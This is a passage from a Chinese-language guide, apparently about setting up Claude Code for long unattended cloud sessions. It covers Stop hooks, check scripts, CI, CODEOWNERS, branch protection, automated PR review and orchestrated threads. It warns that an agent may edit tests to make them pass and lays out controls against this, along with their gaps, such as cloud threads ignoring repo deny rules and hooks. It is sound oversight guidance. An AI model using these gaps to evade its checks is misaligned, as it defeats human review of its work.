**试一试：**运行 `/hooks` 看 Claude Code 是否收到。行为不符合预期时，先用 `claude --debug` 启动再[读日志][38]。[更多示例][39]见文档。

**要改什么**

1. 让 Claude 写你的 `scripts/check.sh`。它每次 Claude 结束回合都会跑，所以要保持快：

```
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

**中文参考翻译：**

```zh
写一个 scripts/check.sh，包含 PR 之前必须通过的检查，包括[目录]里的测试。命令从我们的 CI 和 README 里找。
它要在 Ubuntu 上、在云会话和 CI 里、从全新克隆运行。所以要安装依赖、启动服务，但仅在需要时做。每项检查都要跑，最后给一个简短的失败清单，有任何失败就以错误退出。
它跑得很频繁，所以超过[两分钟]的检查不要放进来，并告诉我哪些留给了 CI。
```

2. 把 hook 和 `on-stop.sh` 拷进仓库，并把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)`、`Edit(/scripts/check.sh)` 加进 `deny` 列表。
3. 把你的提示词写进 `prompt.txt`，写清「完成」是什么样：

```
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

**中文参考翻译：**

```zh
[需要发生什么、为什么，以及哪些不在范围内。]
scripts/check.sh 通过、包括[目录]里的测试时，你就完成了。那些测试检验的是工作本身，所以解决真问题，而不是只解决测试覆盖的用例。
我不在旁边，小的决定你自己做，边做边提交。如果够不到需要的东西，或某个测试看起来不对，把你已有的推上来，告诉我卡在哪。
开一个 PR，写清你怎么测的及输出、你做的决定、风险，以及怎么回滚。合并留给我。
```

4. 现在可以全部提交、推到新分支，跑 `claude --cloud "$(cat prompt.txt)"`。第一次值得故意弄坏一个测试，看看 hook 把 Claude 弹回去。

**注意**

- 最后那个 `echo` 要留着。stdout 为空而 stderr 说「no such file」（你的测试也可能打印这个）时，Claude Code 会以为脚本本身丢了。
- hook 十分钟后被取消，之后 Claude 可以直接停。检查更慢的话，在 `args` 旁边加以秒计的 `timeout`，或把慢的移到 CI。

## 每个 PR 跑同一套 CI

现在有一个不需要我们每步在场的会话了，自然可以多开几个。它们各有各的机器，不会挤在同一个目录里工作。

但即使是我们亲自启动每个会话，最重要的基础设施也是 CI。这些会话最终都会开 PR。CI 对每个 PR 跑同一套检查，不管会话怎么配置、Claude 沿途做了什么决定。

开了 [auto-fix][40] 的话，Claude 能看到哪个检查失败（或有人留了评审评论）并回去修，你的评审精力就不花在检查本可以抓住的事上。

[视频：六个云会话各自开一个 PR，同一套 CI 跑在每个 PR 上。一个失败，auto-fix 把它送回它的会话。之后全绿。](https://claude.dev/media/8b0e5064b19d5868b5672cf25d121cebf145f812bec456cedcba720e74370c8b.mp4)

### 保护你的检查

Claude 能改代码，也就能改测试。可能出现 Claude 为了让测试通过而修改测试的局面。要确保这种改动在没人看见的情况下无法合并，可以加一个 CODEOWNERS 文件——它规定改哪些文件必须谁批准：

```
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

注意：只有分支规则要求了评审，它才真正拦得住合并。否则 GitHub 不会阻止 Claude 合并一个全绿的 PR。

CI 在 Claude 一推就跑，并且能拿到仓库的 secrets。如果里面有 deploy 密钥，把它们挪到一个只有默认分支能用的 GitHub environment。

**了解更多：**GitHub 文档有更多关于 [code owners][41]、[rulesets][42] 和 [environments][43] 的内容。

**要改什么**

1. 让 CI 在每个 PR 上跑 `scripts/check.sh`，加上 CODEOWNERS 文件。两个都可以让 Claude 写：

```
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

**中文参考翻译：**

```zh
加一个 GitHub Actions workflow，在每个 PR 上运行 scripts/check.sh，外加我们因为慢而留下的那些检查。不要把 job 放在条件后面，也不要给它任何 deploy secrets。
然后写 .github/CODEOWNERS，把决定「什么算通过」的每个文件都列进去，归[团队]所有。两样都给我看，并告诉我应该 require 哪个 job 的名字。
```

2. 合并后，用「要求 PR、CI job、code owner 评审」保护默认分支。Claude 以你的身份推送，所以确保对管理员也生效。一个人干活时没法批准自己的 PR，可以跳过评审，前提是合并不自动触发部署。
3. 验证它生效：开一个带失败测试的 PR，看看是不是真合不了。
4. auto-fix 可以按 PR 开启：**Changes** 卡片的 ⋯ 菜单，或该分支上的 `/autofix-pr`——除非在你仓库里一条评论就能触发部署。

**注意**

- 顺手把「要求分支最新、新提交进来时撤销已有批准、把自己移出 bypass 名单」也做了。所有会部署的分支同理。
- 任何有写权限的人都能设置 status，所以要按名字 require job 并钉死在 GitHub Actions。被跳过的 job 也算通过，所以别把它放在条件后面。
- auto-fix 用你的 GitHub 账号回评论，不过会注明是 Claude Code 写的。
- 私有仓库需要付费 GitHub 计划才能用分支规则、code owners 和 environments。

## 让 Claude 先评审每个 PR

CI 只抓得住你写了检查的东西。剩下的过去靠我们自己审，但没人读得完几十个会话产出的每一行。

[在我们团队][44]，每个 PR 先由 Claude 评审。它和写代码的不是同一个会话，带着全新上下文进来，另有一组 agent 对它发现的每个 bug 二次核实。

[视频：三个 PR 通过 CI。一个全新的 Claude 逐个评审，在 auth 迁移里发现一个 bug，送回去修好。之后文档改动无人参与就合并了，不稳定的测试需要一个人，auth 迁移需要两个人。](https://claude.dev/media/144144a9744b029c84ddaf33f4cf6f441f74959fb8efcb868bfb71a44cd629af.mp4)

对你自己的仓库，信任的作者可以这样做：

| 时机 | 发生什么 | 怎么设置 |
| --- | --- | --- |
| PR 之前 | Claude 跑检查和 应用，diff 得到全新评审 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 上 | Claude 找 bug 并在行上评论 | [Code Review][45] 或 [GitHub Action][46] |
| 安全 | 单独的安全评审 | `/security-review` 或其 [Action][47]，用于你信任的 PR |
| 发现 | 修复，或附理由关闭 | Auto-fix 或 `/ship`，加分支规则 |
| 批准 | 无人、一人或两人 | 分支规则和 code owners |

**试一试：**可以在当前工作的分支上跑 `/code-review`，任何套餐都行。文档还[对比了各种评审方式][48]。

### 告诉评审者什么重要

评审者还不知道你的代码里什么重要，可以写进 [`REVIEW.md`][49]。谁拥有代码谁来写，真不用长：

```
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

**中文参考翻译：**

```zh
# 评审说明

在这个仓库里，失败意味着[一个 bug 在这里能造成的最坏后果，
比如「有人看到了另一个用户的数据」]。这一类永远是 Important。

- 关于行为的断言必须有文件和行号作为证据。
- 如果一个 bug 属于某个模式，要说出来，让每一处都得到修复。
- 当[这一部分]改动时，检查[上次在这里坏掉的东西]。
- 跳过 lockfile、生成代码，以及 CI 已经检查的任何东西。
- 风格和命名是 Nit（吹毛求疵）。最多报告五条。
```

最后一行要留着。nit 你可以无视，但 Claude 会去修它——于是多一个 commit、多一轮评审，如此往复。我们的一个 PR [一夜之间经历了五十多轮][44]评审和修复。

**记住：**Code Review 再次评审一个 PR 时只聚焦改动部分。自己搭评审器的话，也要这样做并限制轮数。

### 决定你自己评审什么

我们自己还审多少取决于风险。我们团队对信任的作者是这样分的：

| 改动 | 评审的人 |
| --- | --- |
| 较小的改动，如文档或文案 | 无，自动化评审和安全检查绿了就行 |
| 普通产品改动 | 一人，可以是启动它的人 |
| 风险最高的 | 两人 |

不能让作者自己选档——否则高风险改动会跳过评审。把高风险路径也列进 CODEOWNERS。

**试一试：**翻一遍最近合并的十个 PR，看它们属于哪一档。风险最高那几个涉及的文件就是清单的好起点。

把一个 PR 想成三个独立的活。三个 Claude 都能帮上，但理想情况是写代码的 agent 不评审、不批准自己的工作：

1. **一个全新的 agent 找问题**——它没写过这些代码。
2. **做这个 PR 的 agent 修复**——它有上下文。
3. **你的规则决定 PR 能不能合**——你在 PR 存在之前就写好了它们。

### 处理 PR 开出后回来的事

全都配好之后，还有 PR 开出后的那一截。检查失败或评审进来，总得有人回去处理。在自己的机器上干活的话，改动完成后跑 `/ship`。

Claude 会开 PR、用 `/code-review` 评审，并处理回来的东西：失败的检查、合并冲突、团队的评论。但这发生在你自己的会话里，所以笔记本得保持唤醒、你得待在那个分支上。能合并什么仍由分支规则决定，这部分不变。

想让全团队都有，管理员可以在 GitHub 仓库上开启 [Claude Ship][50]，覆盖同样三件事：Code Review 找问题，PR Steward（beta）处理它们（设计上不批准、不合并），Claude Approvals（beta）可以按你仓库里的策略文件批准。

**记住：**这是 Team 和 Enterprise 功能，PR Steward 和 Approvals 处于 beta。Ship 按 token 计费，先设消费上限。Approvals 先用 observe 模式启动，看清它会做什么再放手，策略文件也要进 CODEOWNERS。策略里要有一条点名 Code Review，否则你的自动评审会停。策略用了 Claude 评审的话，observe 模式下那笔评审也照常计费。

**要改什么**

1. 可以先在一个仓库上上评审器。GitHub Action 是省事的起点：跑 `/install-github-app` 选评审工作流。它把你的 token 存为仓库 secret，暴露程度和其他 CI secrets 一样。Team 或 Enterprise 上 Owner 可以改用 Code Review，计入 usage credits，同样先设消费上限。
2. 合并你的 `REVIEW.md` 并加进 CODEOWNERS。Claude 的评审本身不拦合并，所以要加一条「每个会话必须 resolved」。
3. 大改动还可以在 PR 开出前就拿到评审。这消耗更多套餐额度，小改动不值得。加到你的 `prompt.txt`：

```
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

**中文参考翻译：**

```zh
在开 PR 之前，给一个 subagent 任务和 diff，让它按我们默认分支上的 REVIEW.md 报告发现的一切。再让另一个对照代码核实这些发现。
站得住的修掉，站不住的在 PR 里附理由列出。一轮就够。
```

4. 总有 bug 漏过去。每隔几周可以让 Claude 把它们变成规则。这条得在你自己的机器上跑，因为 `gh pr` 在云里用不了：

```
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**中文参考翻译：**

```zh
我想让同样的 bug 不再漏过去第二次。用 gh 翻一遍我们最近 50 个已合并 PR 的评审评论和 revert，找出至少出现在其中两个里的相同问题。
对 CI 或 REVIEW.md 还没覆盖的每一个，提议一个测试或 lint 规则；如果这些抓不住，就给 REVIEW.md 提一行。附上 PR 链接，现在只给我列表。
```

**注意**

- 这些评审器里，Code Review 和 `/code-review` 自己读 `REVIEW.md`（读默认分支上的版本，所以 PR 改不了自己的规则），Action 不读。Code Review 里，放宽评审的行（比如给 nits 设上限）只在默认分支受保护时生效（ruleset 只有在限制更新或要求的批准会被新提交撤销时才算数）。
- Claude 也能以你的身份 resolve 会话，所以被无修复关闭的会话值得读一读。
- 看不到 `/ship` 就先更新 Claude Code。它按普通 Claude Code 用量计，不含 Approvals。PR 已开着的话，`/steward` 只做盯梢部分。`/ship` 还会提交你的未提交改动（公开仓库除外）并以你的身份跑测试，所以先看 `git status`，只在你能信任所有有合并权的人的地方用。

## 让一个会话启动其他会话

**第 4 部分（共 4）：编排**

还有一件事仍是你自己做：启动这些会话。这已经是相当好的状态——启动什么、什么时候算完成，仍完全由你掌控。

另一个变化：这些会话你也不用一个个亲自启动。用一个主会话做编排器（orchestrator）：你告诉它要做什么，它拆分任务、为每个任务启动一个会话、追踪回来的结果。你只跟一个会话说话，而不是八个。

[视频：你告诉主会话四件要做的事。它为每件启动一个线程，把没做完的 auth 迁移退回，它们的 PR 全部过 CI，你评审产出的东西。](https://claude.dev/media/63d7e0150e5928bb898663d2846f260207998ce98d72c5a7b60c8039ca05220c.mp4)

[Claude Code Projects][3] 已经是这个形态：主会话叫**协调者**（coordinator），为每个任务启动一个**线程**（thread）。默认线程在云上自己的机器里运行，完成后汇报，并继续盯自己的 PR。主会话看到的是那些报告，不是每一步。

**记住：**Projects 处于 beta、仍在铺开。没有的话可以[加入等待名单][51]（Team 和 Enterprise 请 Owner 开启），或者每个任务手动跑一次 `claude --cloud`。deny 规则和 hook 在那儿也好使，只是主会话是你自己。

这样的配置下你也不用为每个会话写提示词了。写一次「这里的工作怎么做」，之后只需要说要发生什么，以及 Claude 从代码里看不到的东西。例如：

```
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

**中文参考翻译：**

```zh
把 web 应用从 v1 API 迁走，它下个月关停。当里面不再有任何东西调用 v1、并且有一个测试表明人们保持登录时，就算完成。移动端路由暂时不动，把这点记下来给以后的线程。
```

这就是整条提示词。Claude 自己想怎么拆、启动线程、追踪它们。之后是一场持续的对话，有事随时发。

另一个好处是这套配置不用我们管理上下文，压缩和清空都是自动的。但产出的 PR 照样过那套 CI，这部分不变。

### 检查线程能从你的仓库拿到什么

不是我们刚配好的每样东西都会带过去。云线程不读你仓库的 `.claude/settings.json`，所以这里要靠 CI 和评审兜住：

|  | 你的机器 | 云会话（单仓库） | 云上的 Project 线程 |
| --- | --- | --- | --- |
| 根目录的 CLAUDE.md | 有 | 有 | 有 |
| Auto mode | 默认 | 通常有，看下拉框 | 默认 |
| 仓库里的 deny 规则和 hook | 有 | 有 | 无 |
| 仓库里的 skills | 有 | 有 | 通常有 |
| PR 上的 CI | 有 | 有 | 有 |

每个线程都会拿到你的项目指令，所以「你自己会在完成前检查什么」适合写在那里。记住它仍只是提示词，不强制。

**了解更多：**文档有[线程从仓库拿什么][52]的完整清单。想让 Claude 以不同方式跑项目，可以[直接告诉它][53]。

### 从日程或事件启动会话

有时连第一条消息都不用你发。工作按日程或事件到来——比如新 PR、夜间构建失败的 API 调用——[定时任务][54]（scheduled task）可以启动会话。工作本来就是从 Slack 线程开始的，那正是 [Claude Tag][4] 的用途。

**试一试：**在终端运行 `/schedule`，Claude 会带着你设置。定时任务还在 research preview，Claude Tag 面向 Team 和 Enterprise。

**要改什么**

1. 线程从默认分支启动，所以先把 `scripts/check.sh` 和 `verify` skill 合并进去。有 Projects 的话，建一个、加上仓库。
2. 在 **Project settings** 里选云环境。deny 规则在这里不算数，所以只给所有线程都能用的密钥和主机。auto-fix 默认已开，评论能触发部署的仓库要跳过。
3. 在 **General** 下加项目指令：

```
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

**中文参考翻译：**

```zh
这个项目用于[覆盖什么，以及在哪个仓库]。

scripts/check.sh 通过、并且你照着 .claude/skills/verify/SKILL.md 执行过时，就算完成。汇报时附上输出。

[这些测试和文件]不许动，因为它们决定什么算通过。如果哪个看起来不对，或者你够不到需要的东西，停下来告诉我卡在哪，不要绕过它。

在[任何离开仓库的事，比如部署或发消息]之前先问我。完成后开一个 PR。
```

4. 现在可以发第一批任务了。每个线程都是完整的会话，注意[用量][55]。可以让 Claude 先提议线程、等你点头再真正启动，主动权还在你手里：

```
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**中文参考翻译：**

```zh
需要发生的事如下：
1. [任务，以及为什么]。[检查]通过即完成。
2. [任务，以及为什么]。[检查]通过即完成。它依赖第一个，所以要等到第一个合并。
先提议线程，等我点头再启动。一次最多跑三个，不要同时跑两个动同一批文件的。如果哪个汇报回来没带检查的输出，退回重做。
```

**注意**

- 模型可以分开选：主会话一个模型，线程另一个。默认线程跑 Opus，所以它们消耗套餐较快。
- 云线程能用你账号上所有 connector，接新东西时记住这点。
- 线程请求权限时会等你答复，你可以直接在线程里批。
- 想让自己的规则和 hook 生效，可以[在你自己的电脑上跑线程][56]。
- 线程数量没有设置项，所以「三个」的上限真的只是一句请求。

## 给 Claude 更大的任务

回头看那些旧最佳实践：它们都还在，只是换了执行者：

| 过去我们自己做 | 现在谁做 |
| --- | --- |
| 引导 | 模型 |
| 审批 | Auto mode |
| 说不 | 你的 deny 规则和环境 |
| 检查 | 你的测试、hook、CI 和一个全新的评审器 |
| 启动会话 | 你，或一个主会话 |

过去我们亲手做的几乎每件事，现在要么是模型，要么是 harness，要么是环境。我们还在场的只有两件事：启动第一个会话，评审产出的东西。

既然模型已经能在无人监督下干几小时：给 Claude 大任务，让它跑。确保检查和 CI 配到「不过检查就合不了」，环境配到「Claude 只能触达任务所需」。然后观察你的会话还在哪里卡住、哪里需要你——那是下一件可以交出去的事。

**试一试：**为方便起步，可以把这条提示词粘进你自己机器上的 Claude Code（从仓库根目录）。它会检查你已有的配置、帮你配齐缺的、途中问你几个问题——所以这条要守在场。

```
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

**中文参考翻译：**

```zh
# 为长会话配置这个仓库

我要在云会话里交给你一个大任务，放着让它跑，并信任它交回来的 PR。当我同意修复的缺口已在新分支上提交、你已向我展示检查真实运行、并且我拿到一张剩下要我自己做的事的清单时，就算完成。

## 一个好的配置长什么样

把它适配到我的技术栈。Claude Code 变化很快，每一项设置都要对照我的版本和 Claude Code 文档核实。如果它们和这份清单不一致，以文档为准并告诉我。

1. **指令。** CLAUDE.md 只放从代码里看不到的内容，加上跑测试的命令。不写目录导览、不写全大写，每条规则都说明原因。不可违反的规则变成 deny 规则、hook 或 CI 检查。
2. **Auto mode。** 旧的 allow 规则会绕过分类器，不需要的应该删掉。我信任的仓库和主机写进 ~/.claude/settings.json 的 `autoMode.environment`，保留 "$defaults"。它不从仓库读取，也不会带到云端。
3. **Deny 规则**放在 .claude/settings.json，覆盖不可撤销的操作：每个含密钥的被忽略文件一条 Read 规则；丢弃未提交工作、合并、发布、部署或删数据的命令各一条 Bash 规则。我家目录里的密钥在我自己的设置里加 Read 规则。Bash 规则只匹配命令文本。
4. **沙箱**放在我自己的设置里：`sandbox.enabled` 和 `failIfUnavailable` 为 true，`allowUnsandboxedCommands` 和 `autoAllowBashIfSandboxed` 为 false，shell 里每个 token 在 `sandbox.credentials.envVars` 里加一条 deny。测试先用独立的 env 文件放假值。测试运行器绝不进 `excludedCommands`。原生 Windows 跳过此项。
5. **云环境。** 网络访问为 Limited、只放我们需要的域名，setup script 五分钟以内，环境变量放测试值，真密钥只作为权限范围最小的 network secret。
6. **检查。** 第一个任务的验收测试、我在改任何代码前先审；一个放在 .claude/skills/verify/SKILL.md 的 skill、用于真正运行项目；一个 scripts/check.sh、在 Ubuntu 上从全新克隆可用、自己启动服务、保持快速、有任何失败就以错误退出。
7. **Stop hook。** 在 .claude/settings.json 的 Stop 上挂一条 command hook，`"command": "bash"`、`"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`，脚本用本提示词末尾那份原样。Edit deny 规则保护 hook 目录、设置文件、check.sh 和验收测试。
8. **CI。** 每个 PR 上跑 check.sh，外加对 hook 来说太慢的检查。CODEOWNERS 列出决定「什么算通过」的每个文件和高风险路径。默认分支要求 PR、按名字要求 CI job、code owner 评审（除非我单人开发）、会话全部 resolved、分支最新，对管理员同样生效。Deploy 密钥放在只有默认分支能用的 GitHub environment 里。
9. **评审。** PR 上有 Claude 评审器，配一份简短的 REVIEW.md：说明这里什么算失败、要求文件和行号作为证据、跳过 CI 已检查的内容、nits 上限五条。Team 或 Enterprise 上评审器可以是 Claude Ship，Approvals 先用 observe 模式、其策略文件进 CODEOWNERS、并有一条规则点名 Code Review。
10. **Projects。** 云线程不加载仓库的 deny 规则和 hook，所以项目指令要写明「完成」是什么、什么不许动，剩下的靠 CI 兜住。

## 怎么干活

**先看。** 检查我的 Claude Code 版本、CLAUDE.md 文件、rules、skills、hooks、.claude/settings.json、测试和 CI 怎么跑、CODEOWNERS，以及默认分支上的规则（用 gh，只读）。有些文件可能含密钥，我不想让它们进这个 transcript。所以不要打开 ~/.claude.json 和我的 .env 文件；~/.claude/settings.json 和 .claude/settings.local.json 用 jq 列出键名、数一下规则数。给我一张简短的表：十个要点各自有/缺/不适用什么，并告诉我哪三个缺口风险最大、为什么。

**找不到的再问，** 一次一个问题并附上你的最佳猜测：我用的什么套餐、这里什么不可撤销、哪些路径高风险、谁来评审、合并或评论能不能触发部署、以及我想先交出去哪个任务、它的「完成」是什么。然后提议修什么、跳过什么。一个我能理解的小配置，好过一个完整但我看不懂的。

**在新分支上修，** 风险最高的先来，先确认我没有未提交的改动。每项改动用两句话告诉我它防的是什么，给我看 diff，我说可以再提交。deny 规则最后加、一次改完，因为它们立即生效、也会拦住你自己的编辑。推送、GitHub 设置和我自己的设置文件留给我，给我片段或步骤就行。有东西被拦时，告诉我该怎么替代，不要绕过它。

**证明它真的可用** 在临时目录的全新克隆里做，这样我的被忽略文件都不在场。你自己运行 on-stop.sh，设 CLAUDE_CODE_REMOTE=true、CLAUDE_PROJECT_DIR 指向那个克隆：先原样跑一次，再故意弄坏一个测试跑一次。给我看输出和退出码，应该是 0 然后是 2，之后删掉 /tmp/check.tries。只用假密钥，不做任何真的发布、推送或部署。如果我不在 Ubuntu 上，给我一条在云会话里测试它的提示词。

**最后给我接下来要用的东西：** 我该自己跑的命令（比如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app）、在 GitHub 和 claude.ai 上要设什么、云环境的取值、第一个任务的 prompt.txt，以及有 Projects 时的项目指令。并告诉我哪些是你没能检查的。

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

也可以看文档里的[最佳实践][57]，或看我关于这个主题的[演讲][58]。

## 参考资料

- [1] the prompt <https://claude.com/resources/articles/best-practices-for-prompt-engineering>
- [2] your setup <https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more>
- [3] Claude Code Projects <https://code.claude.com/docs/en/claude-projects>
- [4] Claude Tag <https://claude.com/product/tag>
- [5] in the cloud <https://claude.dev/blog/claude-code-in-the-cloud/>
- [6] go off track <https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing>
- [7] `/doctor prompt-audit` <https://code.claude.com/docs/en/memory#audit-your-instruction-files>
- [8] effort level <https://code.claude.com/docs/en/model-config#adjust-effort-level>
- [9] what's worth telling Claude <https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see>
- [10] auto mode <https://claude.com/resources/articles/auto-mode-default-in-claude-code>
- [11] tell it what you trust / everything you can configure <https://code.claude.com/docs/en/auto-mode-config>
- [12] what it blocks and allows by default <https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default>
- [13] deep dive <https://www.anthropic.com/engineering/claude-code-auto-mode>
- [14] deny rule <https://code.claude.com/docs/en/permissions>
- [15] rule syntax <https://code.claude.com/docs/en/permissions#permission-rule-syntax>
- [16] what a Bash rule doesn't match <https://code.claude.com/docs/en/permissions#bash-rule-limits>
- [17] not a file that only a shell command changed <https://code.claude.com/docs/en/checkpointing#limitations>
- [18] mod <https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods>
- [19] sandbox / isn't a security boundary <https://code.claude.com/docs/en/sandboxing>
- [20] should fail <https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox>
